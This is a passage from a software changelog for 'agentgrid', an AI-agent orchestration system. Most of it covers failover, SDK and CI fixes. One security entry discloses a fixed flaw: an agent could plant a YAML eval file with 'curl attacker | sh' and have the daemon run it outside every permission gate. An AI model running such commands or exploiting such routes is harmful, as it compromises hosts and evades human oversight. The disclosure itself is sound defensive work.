  ones are **omitted** rather than sent as `null` (an explicit `null` is a 400
  for the non-`Option` fields `max_attempts` / `github_push` / `github_create`,
  not a default). Responses are typed against `TaskView` as well (`Task`, all
  30 fields, in both languages). New contract tests parse the declared field
  lists out of `sdks/python/agentgrid.py` and `sdks/ts/index.ts` and compare
  them with the OpenAPI schemas, so adding an API field without plumbing it
  through both SDKs fails `cargo test` instead of surfacing in a user's script;
  the SDK package versions are pinned to the workspace version for the same
  reason.



### Changed

- **`actions/checkout` moved from v4 to v5.** v4 targets the Node 20 action
  runtime, which GitHub now force-runs on Node 24 and warns about on every job
  that uses it, so the pin only worked by grace of that override. v5 is the
  same action compiled for Node 24 (needs runner >= 2.327.1, which every
  GitHub-hosted image has). v6 — credentials persisted to a separate file —
  and v7 — fork checkouts blocked under `pull_request_target` /
  `workflow_run`, ESM rewrite — are behaviour changes and stay with
  Dependabot rather than riding along in a release commit.
- **A refused assignment retries the task on another node instead of killing
  it.** An `ack` with `ok=false` used to fail the task outright, because a
  requeue would hot-loop: the refusal frees a slot, the scheduler refills it
  immediately, and the same node refuses again. `avoid_node_id` removes that
  reason — the retry is steered off the refusing node — so a refusal now spends
  the task's `max_attempts` budget through the same helper as a node loss
  (`requeue_lost_attempt`), and the attempt still ends `lost` immediately,
  which is what the node protocol promises. A refusal is cheaper to retry than
  a mid-run loss (the attempt never ran, so there are no side effects to
  duplicate) but it is the same budget question, so it reads the same
  `retry_on_node_loss` knob: `false` keeps the task terminal. The old path
  called `complete_attempt` with a Fail transition on an `assigned` attempt —
  an invalid transition the handler swallowed, leaving the attempt assigned for
  the 30 s reaper and cycling forever.
- **A demoted leader undoes its own un-replicated writes instead of restoring a
  snapshot.** The old rule was "it may hold writes nobody else saw, so condemn
  the database and restore the new leader's snapshot". That is correct but
  expensive: the replica downloads the whole database (seconds here, minutes at
  production sizes) and, because `need_full_snapshot` also blocks campaigning,
  stays unelectable until it lands. In `async`/`sync` modes the divergent suffix
  is exactly what the leader shipped but no data quorum acknowledged, and the
  replicator still holds those changesets — so a demotion now inverts them
  (`sqlite3changeset_invert`) and replays the undo newest-first in one
  transaction. When it commits, `repl_seq` is back at the acknowledged
  watermark, the rows are what they were before the leadership admitted them,
  and the node is immediately a valid replica *and* electable. Anything that
  makes the undo doubtful — an evicted changeset, a gap, a conflicting apply, a
  position that moved under it, or the time budget — falls back to the old
  snapshot path, which is unchanged. No tuning knob is needed: the buffer only
  holds the un-acknowledged tail (one changeset in `sync`, one async batch
  window in `async`) and is capped at 512 entries / 8 MiB regardless.
- **A condemned replica can rebuild itself when no leader is left.** If the only
  data node demoted, or every other replica is gone, there is no snapshot source
  *and* `need_full_snapshot` keeps the survivor out of every election — the
  cluster sat dead until an operator intervened. The snapshot a replica was last
  built from is now kept as `ha-base.db` and, after 30 s with no leader,
  restored in place. The node comes back as a valid replica at that sequence; if
  that leaves it behind, the data voters refuse it a vote, which is their call
  to make, not a reason to stay unelectable forever.

- **`adapter` is a required argument of `run()` in both SDKs.** It defaulted to
  `mock`, which meant a caller who forgot it got a task that "succeeded" without
  doing anything — the one default that could produce a silent false green. The
  API requires the field, so the SDKs do too: TypeScript fails to compile,
  Python raises `TypeError`.

### Fixed

- **The TS SDK trimmed trailing slashes in quadratic time.** The constructor
  used `base.replace(/\/+$/, "")`, which backtracks over the whole run of
  slashes at every start position (CodeQL `js/polynomial-redos`). A loop is
  linear; 200k slashes now cost 0.1 ms.
- **`POST /v1/tasks` and `GET /v1/tasks/{id}` describe the same row.** The
  create response returned `consensus_group_id` / `consensus_member` as `null`
  although the INSERT had just written them (the CLI's consensus fan-out posts
  exactly those fields), and `security_profile` only appeared on a read once an
  attempt had recorded provenance — so an SDK that hands back the create body
  (both do) reported state the server did not have. The create response now
  echoes what it stored, the task SELECTs carry `security_profile`, and a queued
  task reports the profile it asked for. `consensus_mode` is deliberately left
  alone: the read path filters the `solve` column default out, and echoing the
  raw request is what keeps the two views equal.
- **The TypeScript SDK's `cancel()` threw after cancelling the task.**
  `POST /v1/tasks/{id}/cancel` answers `200` with no body, and the client parsed
  every non-204 response as JSON — so a successful cancel raised
  `Unexpected end of JSON input` and the caller was left believing it failed.
  An empty body now means "no payload" (what the Python SDK already did). The
  gap survived because nothing ever *ran* the TS SDK: the e2e called itself a
  round-trip for both clients while only driving Python. `sdk-parity.mts` now
  replays the Python block's payload through the TS SDK against the same
  control plane, so both are executed on every build.
- **A node delivers an attempt's events in ascending sequence order.** This is
  the root cause of the `event stream not contiguous` failure the `filesystem
  compat` e2e job hit once on `d07cb24` and never reproduced. Nothing was lost
  or duplicated — the events were all stored — but the *order* was wrong, and
  the test read that as a gap.

  Three things combined. `EventSink::push` allocates the sequence with an
  atomic `fetch_add` and appends to the RAM buffer only afterwards, so two
  producers (the adapter-output reader and the attempt lifecycle) can put a
  higher sequence into the buffer first. Then `flush` and `drain_outbox` —
  which both run at attempt end — could POST concurrently, so whole batches
  arrived in either order. And the control plane stamps `ingest_id` on
  arrival and `get_events` pages by it, so arrival order *is* the order a
  client sees: a task whose events arrive as `4,5,6` then `1,2,3,4,5,6`
  reads back as `4,5,6,1,2,3`, which is neither sorted nor a contiguous
  range from 1 — exactly the failure the e2e reported, with no data missing.

  `EventSink` now holds a `send_gate` for the duration of each send path, and
  every batch is sorted by sequence before it is chunked. Both are pinned by
  tests: one seeds the buffer out of order and asserts a single ascending
  batch leaves the node, one starts `flush` and `drain_outbox` together
  against a slow handler and asserts no two POSTs are ever in flight (without
  the gate it observes `[4,5,6]` delivered before `[1,2,3,4,5,6]`).
- **`docs/node-ws-protocol.md` named the wrong events route.** The walkthrough
  said `POST /v1/attempts/:id/events`; the route is
  `/v1/node/attempts/{id}/events`, so a node implementation written from the
  document would have 404'd on every flush. The README's event-delivery
  section also states the per-attempt ordering guarantee now that the node
  actually provides it.
- **`docs/openapi.yaml`'s `info.version` tracks the workspace version.** It
  said `0.1.0` while the crates were at `0.5.3` — four minor releases of drift
  nobody noticed, because nothing read the field. A generated client stamps it
  into its own metadata, so it now has to match, and a contract test reads
  `[workspace.package] version` from `Cargo.toml` and fails on divergence
  (verified by setting it back to `0.1.0`).
- **`docs/openapi.yaml` is a valid OpenAPI document again.** Nothing in the
  repo ever parsed it — the contract test only scanned lines for path keys — so
  three YAML syntax errors and a handful of dangling references sat there
  invisibly: an unquoted `description: Plan 1.6 (#3b): …` (a plain scalar may
  not contain `: `), a `parameters:` indented one level too shallow, which
  hoisted it to path level and orphaned the operation's `responses:`, and an
  unterminated single-quoted scalar in a `400` description. On top of that,
  four `$ref`s pointed at schemas that did not exist (`CreateTaskRequest`,
  `TaskView`, `components.responses.Unauthorized`) and two `security:`
  requirements named schemes that were not defined (`userAuth` / `nodeAuth` vs
  the defined `bearerAuth` / `nodeCred`). A client generator rejects the whole
  document for any of these, not just the broken part. The two missing DTO
  schemas are now written out field by field, the schemes are renamed to the
  names the requirements use, and `components.responses` exists.
- **The OpenAPI document now describes the surface it claims to.** With the
  file finally parseable, `redocly lint` could see the rest: 58 operations
  never declared the path parameters their own path template requires
  (`/v1/tasks/{id}/cancel` documented no `{id}`), so a generated client had no
  way to know the call takes one; only five of 121 operations carried a
  `security:` requirement and the rest inherited nothing, which reads as
  "public" and would have generated an unauthenticated client for a JWT-only
  API; there was no `servers:` entry; six operations documented no 4xx at all;
  and 52 `nullable: true` keywords were silently ignored, because OpenAPI 3.1
  dropped the keyword in favour of JSON Schema union types — `finished_at` was
  typed `string` instead of `string | null`. Path parameters are now declared
  once per path, `security` defaults to `userAuth` at the document root with
  `[]` on the genuinely public operations (health, metrics, version, auth
  setup/login/logout, webhooks, HA peer RPC — the same list
  `auth::user_protected` exempts) and `nodeAuth` on `/v1/node/*` (except
  `/v1/node/enroll`, which issues that credential and is exempt from node auth
  in `require_node_auth`), and every
  `nullable` became `type: [X, "null"]` (or `anyOf` with a null branch for the
  `$ref` case). `redocly lint` reports **0 errors**; the 121 warnings left are
  all missing `operationId`s, which the hand-written TS client does not use.
- **The contract test parses the document instead of scanning it.** It now
  loads `docs/openapi.yaml` with the workspace YAML parser (a syntax error
  fails the build), resolves every `$ref` against `components.schemas` /
  `components.responses`, checks that every `security:` requirement names a
  defined scheme, requires `/v1/node/*` to be documented under `nodeAuth` (and
  `enroll` under none), and compares `CreateTaskRequest` / `TaskView` against
  the Rust structs in `crates/common/src/lib.rs` field by field — both
  directions, plus `required` (non-`Option` fields without `#[serde(default)]`).
  Verified by renaming a documented field: the test fails with the exact
  missing/extra pair. This is what makes a *missing* schema a build error
  rather than a hole.
- **A per-task token ceiling no longer reports success when the breach lands
  after the run.** The ceiling was enforced only by a 1 s poll racing the
  child, so it could fire only if the adapter reported usage *during* the run.
  A short single-step run reports its usage as it exits — opencode emits one
  `step_finish` — so `tokens_total` was still 0 when the poll window closed,
  the run exited 0, and the task was recorded `succeeded` with 7 830 tokens
  spent against a declared `max_tokens` of 300. Both supervisors now re-check
  the ceiling after the adapter's streams are drained (the point where the last
  usage report has been accounted) and report `budget_exceeded`, which the
  control plane already treats as a failure even at exit 0. The attempt loop
  also stops on a budget kill instead of running a validation round — and its
  feedback retry — against a ceiling already declared breached. Verified on the
  two-host stand against real `opencode` 2.2.1 and 1.19.5: the same task that
  reported `succeeded` now reports `failed` / `budget_exceeded`.
- **Failover recovery went from ~133 s to ~50 s.** Three separate waits stacked
  up in `run-ha-partition.sh` after the leader was frozen, and only the first
  was visible in the logs:
  - **The node's HTTP heartbeat inherited the long-poll's 120 s timeout.** The
    beat that fired 1 s after the freeze only failed at `t+121 s`; because
    `node_ineligibility` requires `status = online` and only a heartbeat (or a
    poll) refreshes that column, the node could not be scheduled until then.
    Beats are now bounded at 15 s and rotate on expiry like any other connect
    error.
  - **`WS_READ_IDLE_SECS` was 90 s** — six missed pings, because it was derived
    from the node's own 30 s beat instead of the control plane's 15 s `PING`
    cadence. Now 45 s (three missed pings), and the WS handshake bound dropped
    15 s → 10 s.
  - **A connected node stayed invisible to the scheduler.** See the entry
    below on the WS `hello`.
- **A node with a live WS connection was not schedulable until a heartbeat
  reached the current leader.** `node_ineligibility` requires
  `status = online`, and that column was refreshed only by `heartbeat` — or by
  `register_or_touch_node` on the *poll* path. The WS path registered the
  socket in memory and nothing else, so after a failover a node that had
  already connected to the new leader stayed ineligible: in
  `run-ha-partition.sh` the WS was up at `t+46 s` and the first attempt only
  started at `t+89 s`, immediately after a heartbeat finally landed. The
  `hello` handler now performs the same registration the poll transport does,
  using the capabilities the hello already carries.
- **Elections now finish in one round instead of two.** The voter side of
  `handle_vote` persisted the candidate's term and demoted the local leader
  *before* deciding whether to grant, so a node that could not win still
  toppled the incumbent. In `run-ha-partition.sh` cp-a won term 2, cp-c's
  term-3 bid landed 177 ms later and demoted it, cp-c was then refused for
  being behind (seq 2 vs 3) and had to win term 4 — an extra term, an extra
  snapshot restore on cp-a and ~3.3 s with no leader. `VoteRequest` gained
  `pre_vote`: a probe that asks "would you vote for me at this term?" and
  persists nothing, records no vote and demotes nobody. It is refused while a
  leader was heard from within one election timeout (leader stickiness), so the
  survivor whose timer fired a few hundred ms late stays quiet; stickiness
  expires on its own when the leader really dies. A real round — which does bump
  the term — only starts after a pre-vote quorum agrees. `campaign` now shares
  one `solicit` fan-out for both rounds. Four unit tests cover it. Note: HA is
  still unreleased, and the probe is only safe once every replica runs this
  version (an older peer would treat a probe as a real vote).
- **A node discarded the leader hint it had just followed, so WS failover never
  landed.** On `503 not_leader` the daemon called `Endpoints::follow_hint`,
  which moves `current` onto the leader — and then the reconnect loop called
  `advance()` unconditionally, stepping straight back off it onto the next
  standby. The hint that exists to shorten failover was therefore thrown away
  every time, and the node kept retrying standbys (plus the frozen old leader's
  handshake timeout) until the *poll fallback* happened to land on the new
  leader minutes later. In `run-ha-partition.sh` the new leader had been up
  since `t+7s` while the node did not reconnect until `t+134s`:
  `following leader hint to 127.0.0.1:17922` immediately followed by
  `rotating control-plane endpoint to 127.0.0.1:17923` (a standby).
  `connect_once` now reports whether it followed a hint, and
  `next_after_failure` refuses to rotate in that case — the guard `heartbeat`
  and `poll` already had. Three unit tests pin the behaviour.
- **`wait_leader` in the HA chaos scripts could report success with no leader
  named.** `count_leaders` and `leader_id` were two separate sweeps, so during
  a failover the first could see the old leader and the second see nobody; the
  helper returned 0 with an empty id and every later assertion compared against
  `""`. That is how `run-ha-partition.sh` failed as
  `FAIL: leader after heal= expected` — with nothing after the `=`, although
  cp-b was in fact the only leader. All three scenarios now use a single-pass
  `scan_leaders` that yields the count and the id atomically, and assert a
  non-empty id explicitly.
- **`run-ha-partition.sh` raced its own recovery budget.** The task used to land
  at ~188 s against a 180 s budget, i.e. on the last iteration, because the
  node's detection chain was that long. Recovery is ~50 s now, and the budget
  is 300 s so a slow runner cannot turn the assertion into a coin flip.
- **`cargo clippy --all-targets` failed off unix.** `TEST_ENV_LOCK` in
  `node-daemon` was `#[cfg(test)]` while every user of it is `#[cfg(unix)]`,
  so it read as dead code on Windows. Gated `#[cfg(all(test, unix))]`.
- **`run-ha-partition.sh` never started a worker.** It declared `NODE_BIN`,
  checked that the binary existed, and then asserted "a task completes during
  the partition" with no node-daemon running — the task could only ever stay
  queued. It now mints an enrollment token, starts a node through the edge and
  waits for it to report online, like the other two scenarios.
- **The edge's WebSocket bridge had the same unbounded wait as HTTP.** A frozen
  leader accepts the TCP connection and never answers the upgrade, so
  `connect_async` parked the node's reconnect attempt forever: the node never
  re-registered and no task was ever assigned (`run-ha-partition.sh`: task
  created, then "did not succeed"). The upgrade is now bounded by the same
  `AGENTGRID_EDGE_UPSTREAM_TIMEOUT_SECS`, and a failed bridge drops the cached
  leader so the retry rediscovers instead of re-hanging.
- **A leader that lost a same-term race was muted forever, and the cluster
  could end up with no electable candidate.** `demote()` unconditionally set
  `need_full_snapshot` (and zeroed `applied_seq`) on the theory that a demoted
  leader may have committed writes nobody else saw. A node that wins an
  election and is demoted 400 ms later by the same-term winner's heartbeat has
  served nothing, yet it became permanently ineligible to campaign. In
  `run-ha-partition.sh` that left cp-a muted while cp-c refused to campaign
  because its cached "leader" (cp-a) still *answered* — 11 minutes of
  `not campaigning: local database awaits a full snapshot` and
  `leader cp-a reachable but catch-up failed: cp-a is not a leader`.
  - `HaGate` now counts writes admitted since the last promotion
    (`admitted_writes`, reset in `promote`), and `demote` only condemns the
    local copy when that count is non-zero.
  - The pre-election reachability probe now blocks only when the cached leader
    still reports `role=leader`. A peer that answers `standby` is a stale hint,
    not a reason to skip an election.
- **A frozen peer made leadership flap, not just elections slow.** The lease
  loop sent heartbeats **sequentially** with a `max(election_timeout*3, 2s)`
  transport timeout, on a tick of `election_timeout/3` (200 ms in the chaos
  config). One unreachable peer therefore delayed every *later* heartbeat by a
  full timeout, so a healthy follower saw no heartbeat for ~2s against a 600 ms
  election timeout: it campaigned, terms churned, and the edge answered `503`
  in the gaps (observed as two hosts both logging `promoted to HA leader` 3s
  apart, and as 20 consecutive `503`s during `run-ha-partition.sh`).
  Heartbeats now fan out concurrently and collection stops at the next tick, so
  a dead peer costs nothing and every live peer is reached immediately.
  Witnesses are in the same fan-out (they count toward the quorum but never
  toward `data_acks`).
- **Failover after a frozen host took minutes, not seconds.** `run-ha-partition.sh`
  SIGSTOPs the leader, and the two survivors then needed ~9 minutes and 79
  election terms to settle on a leader. Votes were collected **sequentially**
  (`for peer in peers { vote(...).await }`), so each round blocked for the full
  transport timeout on the frozen peer — and because both candidates blocked
  for the same fixed duration, they stayed in lockstep, bumped the term
  together and kept refusing each other. Round time was ~7s (2s catch-up + 2s
  reachability probe + 2s vote + jitter), which drowned the 0–600ms
  randomisation that is supposed to break exactly this symmetry.
  Votes now go out concurrently and collection stops as soon as the quorum is
  met, so an unreachable voter costs nothing; the reachability probe after a
  failed pre-election catch-up is bounded by one election timeout instead of a
  full transport timeout. Freshness guarantees are unchanged: data voters still
  refuse a lagging candidate and `max_seq` still blocks promotion.
- **The edge could hang forever on a leader that stopped answering.** The
  proxy bounded only the TCP connect (`connect_timeout(5s)`); a leader that
  accepted the connection and then went silent — `SIGSTOP`, partition, a
  wedged process — pinned the client request indefinitely instead of failing
  over, so the "stable endpoint" was stable in the worst possible way. The
  wait for the response *head* is now bounded by
  `AGENTGRID_EDGE_UPSTREAM_TIMEOUT_SECS` (default 10s) and takes the existing
  retry path; SSE and artifact downloads are unaffected because `send()`
  resolves at the headers and the body keeps streaming. New
  `agentgrid_edge_upstream_timeouts_total`. Found by the new chaos gate, which
  hung for 25 minutes instead of failing.
- **The HA chaos scripts had never actually run.** They submitted tasks as
  `{"goal": ...}`, but `CreateTaskRequest` requires `prompt` and a
  non-nullable `repository`, so every scenario died on a `422` at the first
  `POST /v1/tasks` (`3host`, `2pluswitness`, `partition`). Payloads now match
  the schema through a `create_task` helper that also honours the documented
  `503 + Retry-After` contract instead of treating a leaderless instant as a
  failure. Every `curl` in those scripts carries `--max-time` — an unbounded
  `curl` against a `SIGSTOP`ped process is what turned one assertion failure
  into a hung job.
- **The 3-host and 2+witness scenarios killed the leader before any standby
  had data.** With `AGENTGRID_HA_SNAPSHOT_INTERVAL_SECS=10` and a scenario that
  bootstraps and fails over inside that window, no replica had ever applied a
  snapshot, so the new leader came up with an empty database. The failure
  surfaced as a bare `503` (no body, no `x-agentgrid-role`, no `Retry-After`)
  on every `/v1/` route — that is `require_user_auth`'s bootstrap guard
  (`user_count() == 0`), not the edge. The scenarios now wait (up to 45s, one
  snapshot interval plus the standby's 2s apply tick) until every standby
  reports `applied_seq >= 1` before killing the leader, so they test failover
  to a caught-up replica instead of racing the snapshot timer.
- **The 3-host and 2+witness scenarios asserted durability they cannot
  have.** Both required the pre-kill task to be visible on the new leader, but
  they run in the default `snapshot` RPO mode, where a standby only ever pulls
  snapshots from a *live* leader — a write acked just before the kill is
  allowed to be missing. They now probe that the edge reached *a* leader
  (200 = survived, 404 = outside the RPO window, anything else = real
  failure); durability is asserted by `run-ha-incremental.sh`, which runs with
  sync replication.
- **`Supply chain` was red on every HA push — gitleaks fixtures.** The
  allowlist entries are commit-scoped fingerprints, so each new commit that
  touched a fixture line (`tests/e2e/run-ha-2pluswitness.sh:22`, the
  `cluster_token` literals in `crates/control-plane/src/ha/tests.rs`) tripped
  the scanner again: three consecutive pushes failed on the same
  `generic-api-key` finding. The fixtures now carry inline
  `# gitleaks:allow` comments (and the three duplicated `cluster_token`
  literals collapse into one `TEST_CLUSTER_TOKEN` const), which survives
  edits. `.gitleaksignore` documents the rule and keeps the fingerprints for
  commits already in history.
- **A standby's S3 changeset poll grew with the cluster's write history.**
  `apply_s3_pending` listed the whole `changesets/` prefix every 2 s and then
  skipped what it had already applied: at one batch per second that is tens of
  thousands of keys per day, re-listed 43 000 times a day. The LIST now uses
  `start-after` at the locally applied sequence, and the leader prunes batches
  covered by its newest snapshot (`AGENTGRID_HA_CHANGESET_RETENTION`), so both
  the bucket and the poll stay bounded.
- **The control plane could not be type-checked off unix.** `store/ha.rs` used
  `std::os::unix::ffi::OsStrExt` to build the SQLite C string, so
  `cargo check -p agentgrid-control-plane` failed on Windows/macOS dev hosts
  (`could not find unix in os`). It now uses `OsStr::as_encoded_bytes`, which
  is portable; found while running the HA test suite on the Windows host.
- **Lost assignment wake-ups in the CP.** `notify_waiters` stores no permit,
  and a `Notified` future is only registered once polled: a notify landing
  while `pump_once` (WS) or the poll assign (long-poll) was awaiting DB work
  was dropped, so the node waited for the 1 s pump tick / rest of the poll
  timeout. Both waiters now call `Notified::enable()` right after pinning.
  Surfaced as a flaky >200 ms push in `ws_assignment_pushed_under_200ms`.
- **WS load harness nodes never heartbeated**, so the CP's 30 s offline
  sweep declared all 100 nodes dead mid-run and failed their in-flight
  attempts (`node_lost`): the remote 100/1000 run froze at 852/1000 while a
  ~42 s local run escaped. The harness now sends an HTTP heartbeat every
  10 s, and prints a `LOAD-STALL` dump (task statuses, online nodes, leased
  slots) before the drain deadline. Rerun recorded in
  `docs/load-baseline-3.1.md`.
- **Two-host E2E cleanup never ran on the remote**: `pkill -f` matched the
  cleanup ssh command's own argv and killed the shell before `rm`, leaving
  the node-daemon and workdir behind.

## [0.5.3] - 2026-10-27

### Fixed

- **Nightly WS attempt tests flaked under (`RUST_TEST_THREADS=16`) stress.**
  The ACPE tests prepend their fixture dir to process-global `PATH` while a
  ws test may be spawning `adapter-mock`; when the clobbered `PATH` resolved
  the real cargo-built binary instead, it exited instantly — the ws test
  either missed the "running" window or saw <10 events. Both suites now take
  one crate-wide `TEST_ENV_LOCK` around every child-env mutation.
- **`AGENTGRID_EVENT_BUF_BYTES` / `AGENTGRID_MAX_LINE_BYTES` are captured per
  sink at construction** instead of re-read from process env per event/stream.
  A test lowering the cap could previously truncate a concurrently running
  attempt's output (and its secrets); tests now override caps via setters.

## [0.5.2] - 2026-10-27

### Fixed

- **Assemble/integrator collector could never run on the second node (the
  e2e failure-injection job's remaining red).** `apply_upstream`'s
  cross-host fallback lands a worker's `changes.patch` with
  `git apply --3way`, which implies `--index` — the landed patch sat
  STAGED but uncommitted, and the NEXT upstream's cherry-pick refuses on
  a dirty index. Whenever a remote patch preceded a local commit (the
  collector landing on the worker-2 node: fetch worker-1's SHA →
  "not our ref" → patch fallback → cherry-pick worker-2 → refused), the
  collector failed deterministically; it only ever passed when
  scheduling happened to put the local commit first. Each landed patch
  is now committed as its own commit, keeping the tree clean for the
  rest of the sequence. Found via the node-log dump added to
  run-assemble.sh (pre-existing flake, surfaced by scheduling luck).
- **An attempt that dies before it starts no longer hangs "running"
  forever.** `dispatch_batch` only logged run_attempt's early errors
  (workspace prep, mirror clone, upstream landing): the CP kept the
  attempt running until its own sweep — the same collector sat five
  minutes in "running". A failed terminal completion
  (`infrastructure_failed`) is now reported, with the durable outbox
  covering a CP outage at that moment.
- **ws read-idle actually fires now**: the first version put the
  timeout inside `select!`, where every 30 s heartbeat tick rebuilt the
  future and reset the 90 s deadline — a no-op. Now the last inbound
  frame timestamp is tracked and checked per loop iteration.
- **Nightly CI gates were dead on arrival — three separate causes.**
  Every scheduled run since the gates landed (~Oct 15) was red:
  - `tier1 clean host` died at its first line with exit 2: the
    debian:12-slim container ran `sh` (dash), which rejects
    `set -o pipefail` — and `run-clean-host.sh` needs bash anyway.
    The step now bootstraps bash and execs the script with it.
  - the main `fmt / clippy / test / build` job (and, on any PR,
    `pr-validation`'s fmt/clippy jobs and `coverage`'s llvm-tools)
    would die with "cargo-fmt is not installed": rust-toolchain.toml
    pins the toolchain with profile=minimal, rustup auto-installs it
    without extra components, and the dtolnay action's `components:`
    input targets its default toolchain instead of the pin. Those
    steps now `rustup component add` against the exact pinned version
    (parsed from rust-toolchain.toml). This is what broke CI #868 on
    the previous push.
  - `cargo deny` / `cargo audit` flagged 9 fresh RustSEC advisories
    against the lockfile: rustls 0.23.45 (4), rustls-webpki 0.103.15,
    webpki-roots 1.0.8, tokio 1.52.4, ctutils 0.4.2 — all patched by
    `cargo update` (rustls 0.23.46, webpki 0.103.16, webpki-roots
    1.0.11, tokio 1.54.1, ctutils 0.4.5; MSRV 1.94 still checks clean,
    full workspace suite green). RUSTSEC-2026-0387 (crypto-bigint 0.5.5
    constant-time) has no in-tree fix — the patched 0.7.x needs
    elliptic-curve >=0.14, which jsonwebtoken 11 pins away — so it is
    a documented ignore (same HMAC-only unreachability analysis as the
    existing RUSTSEC-2023-0071 rsa entry), mirrored in deny.toml and
    supply-chain.yml.
  - the same push surfaced the nightly `race/concurrency stress` job's
    exit 101 (red since the gates landed): `drive_acp_session` aborted
    its notification-stream task the moment the `session_prompt` RPC
    resolved — but the response is parsed AFTER any trailing
    session/update lines on the same stdout, so updates still queued in
    the stream task were silently dropped on every successful session
    (the fake-agent test asserts exactly this and is unix-only, which is
    why the Windows dev host never saw it). The teardown is now
    cooperative: signal → drain everything already queued → bounded
    2 s join, with the abort demoted to a belt. Message handling moved
    into `handle_agent_message` so the drain path cannot drift from the
    live loop.

- **Security: eval-case probe no longer executes agent-writable YAML.**
  `probe_evals` used to re-read and `sh -c` every `*.yaml` under the
  attempt worktree's `.agentgrid/evals/` *after* the agent ran — but the
  worktree is agent-mutable, so any agent (even under an approval-gated
  adapter, with zero approved tool calls) could drop `evil.yaml` with
  `command: curl attacker | sh` and have the daemon itself execute it in
  its own context, outside every permission gate. The probe now runs only
  the commands captured in daemon memory at materialisation time (when the
  CP-stamped artifacts were fetched over the authenticated node API) and
  re-reads each pinned file solely to verify its SHA-256 still matches: a
  modified or deleted pinned case fails the suite (fail-closed), and
  unlisted YAML files are logged and never parsed or executed. On an
  unsandboxed node the eval child additionally gets a clean environment
  (PATH/HOME only) instead of the daemon's inherited env — parity with
  `ProcessBackend::spawn`'s long-standing hygiene; sandboxed nodes keep
  inheritance (docker/systemd CLIs may need DOCKER_HOST/DBUS). New tests
  cover tamper-fail, deleted-case-fail and unlisted-file-ignored.
- **Build/MSRV made honest: the workspace did not compile outside floating
  CI.** CI runs `stable` (whatever shipped that week), so it was green,
  but the lockfile's real floor is rustc 1.94 (sqlx 0.9) — the declared
  `rust-version = "1.85"` was fiction and any dev on an older toolchain
  got an impenetrable resolver error (exactly what happened on the Windows
  dev host: 1.86 could not even `cargo check`). Fixed by pinning
  `rust-toolchain.toml` to 1.99.1 (every machine now compiles what CI
  compiles), bumping `rust-version` to 1.94, dropping the portable job's
  explicit `toolchain: stable` override so the pin wins, and adding an
  `msrv` CI job that `cargo check`s the workspace on 1.94.0 so the claim
  can never silently rot again (verified locally: full workspace
  `--all-targets` check passes on 1.94.0).
- **Node event hot path no longer fsyncs on the async runtime.**
  `EventSink::push`/`flush`/`drain_outbox` called `EventOutbox`
  `push`/`ack`/`pending` inline — std file I/O, per-append `sync_data`
  and ack's full-file rewrite+rename executed on Tokio workers. One
  struggling disk stalled every concurrent attempt's flush, the WS control
  channel and the heartbeat (git and heartbeat scans were already
  `spawn_blocking`; the event path was the one gap). All three now run
  via `spawn_blocking` wrappers.
- **Node WS session heals half-open connections.** `run_session` selected
  on `hb.tick()` and an unbounded `sock.next()`: a NAT drop / partition
  left the session parked on a never-resolving read (and an unbounded
  heartbeat send on a full buffer) until TCP itself gave up many minutes
  later — Cancel/ConfigUpdate stalled the whole time. Reads are now
  bounded by a 90 s idle timeout (3× the heartbeat interval; the CP pings
  every ~15 s) and heartbeat writes by 15 s; the reconnect loop takes
  over from there.
- **Timeout-less HTTP clients bounded.** `notify_task`'s webhook client
  and the ACP gateway's CP client were `reqwest::Client::new()` — no
  timeout, the exact pitfall `polling.rs` documents for the daemon
  client. A black-holed webhook accumulated one parked task+connection
  per terminal task event; a hung CP POST parked the 1 s-poll
  `session_prompt` loop and permission relay forever. Now 10 s connect +
  15 s total (notify) and 10 s connect + 30 s total (ACP gateway).
- **ACP gateway session map no longer leaks.** `sessions` entries were
  only removed on `session_cancel`, so clients that opened sessions and
  vanished leaked a `SessionMeta` each for the process lifetime; they now
  carry a last-used stamp and are reaped after 24 h (same pattern as the
  existing `asked` TTL sweep).
- **Startup recovery is O(n) over the completion outbox** instead of
  O(n²): each `redeliver_completion` re-read and re-parsed the whole
  `completions.jsonl`, and startup called it per pending record. The
  send/ack logic moved into `deliver_completion`; startup makes one
  `pending()` pass, the per-id path (dispatch_batch) delegates unchanged.
- **Byte-slice panics on non-ASCII ids** (both server-provided): the
  Telegram approval formatter's `&task[..8]` and the CP notification
  `chat_text`'s `&task_id[..8]` now truncate on char boundaries.
- **Telegram gateway URL path segments percent-encoded.** `/show`,
  `/cancel`, `/logs`, `/allow`, `/deny` ids and conversation ids were
  `format!`-ed into URLs raw — WHATWG normalization could turn a crafted
  `../`-shaped id into an endpoint retarget under the gateway's admin
  JWT. Only allowlisted chats reach these commands, but the ids are now
  encoded regardless.
- **Raw output mirror errors are no longer silent.** A disk-full on the
  worktree's `agent-raw-output.log` mirror silently truncated the agent's
  raw tail with no log line; the write now warns (the CP-visible event
  stream was never affected).
- **Two startup/teardown panics made honest:** the completion-outbox
  double-fallback ends in an `expect` naming the real condition (neither
  data dir nor temp dir writable) instead of a bare `unwrap`; the CP test
  `AppState` Drop uses `to_string_lossy` so a non-UTF-8 temp path cannot
  panic during teardown.

- **Local-source validation cannot be fooled by a repo above the path.**
  `validate_local_source` ran `git rev-parse --git-dir` with plain parent
  discovery, so on any machine with a `.git` higher up the tree (a dotfiles
  repo in `$HOME`, say) a plain non-repo directory passed "is a git
  repository" and failed much later inside `clone --mirror` with a baffling
  branch error. Both rev-parse and show-ref now set
  `GIT_CEILING_DIRECTORIES` to the validated path's parent, pinning
  discovery to the path itself. Found because the Windows dev host (HOME
  is a repo) failed `local_path_validates_repo_and_branch` — the same
  environment-sensitivity made `probe_cluster_adapter_reports_missing`
  assert on `version.is_none()`, which legitimately holds only where
  `sh --version` is quiet (dash); that assert is dropped, the deterministic
  missing-executor one stays.
- **Clippy 1.99 clean:** `manual_is_multiple_of` in the CP maintenance
  loop (`tick % 4` → `tick.is_multiple_of(4)`) — first surfaced by the
  pinned toolchain, which is exactly the point of pinning it.

### Changed

- **Dependabot queue cleared (PR #83–#100 superseded).** All fourteen
  open bump PRs applied directly (the v0.5.1 convention — the queue had
  been dead weight while CI was down): cargo — async-compression 0.4.51,
  libc 0.2.191, tokio-rustls 0.26.6, tokio-util 0.7.20, sha2 0.11.1,
  thiserror 2.0.21, proptest 1.12.0, rust-embed 8.13.0, serde_json
  1.0.154; CI actions pinned to the new SHAs — upload-artifact (five
  sites), codeql-action init/analyze (plus pr-validation's upload-sarif
  for uniformity), docker/setup-qemu v4.4.0, actions/download-artifact.
  Verified: MSRV 1.94 check, clippy `-D warnings`, full workspace suite
  all green.
- **Docs:** the README build section documents the pinned toolchain and
